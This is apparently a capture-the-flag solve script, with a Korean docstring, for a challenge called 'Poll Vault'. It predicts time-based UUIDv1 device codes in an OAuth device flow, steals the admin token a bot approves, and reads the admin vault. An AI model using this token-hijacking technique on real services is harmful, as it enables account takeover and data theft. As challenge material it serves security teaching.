"""Poll Vault 풀이: 봇은 30초 경계의 .000ms에 device flow를 시작한다.
device_code가 UUIDv1(ms 해상도, node/clock_seq 고정)이므로 그 시각의 코드를 계산해
/device/token을 폴링하면 봇이 승인한 admin 토큰을 가로챌 수 있다."""
import json, time
from pollvault import code_for_ms, token, req

now = int(time.time())
for k in range(1, 4):  # 바로 직전 경계부터 최대 3개만 (봇 승인 지연을 감안)
    ms = (now // 30 - k) * 30_000
    c = code_for_ms(ms)
    st, body = token(c)
    print(time.strftime("%H:%M:%S", time.gmtime(ms / 1000)), c, st, body)
    if st == 200:
        tok = json.loads(body)["access_token"]
        print(req("GET", "/admin/vault", headers={"Authorization": f"Bearer {tok}"}))
        break
    time.sleep(5)
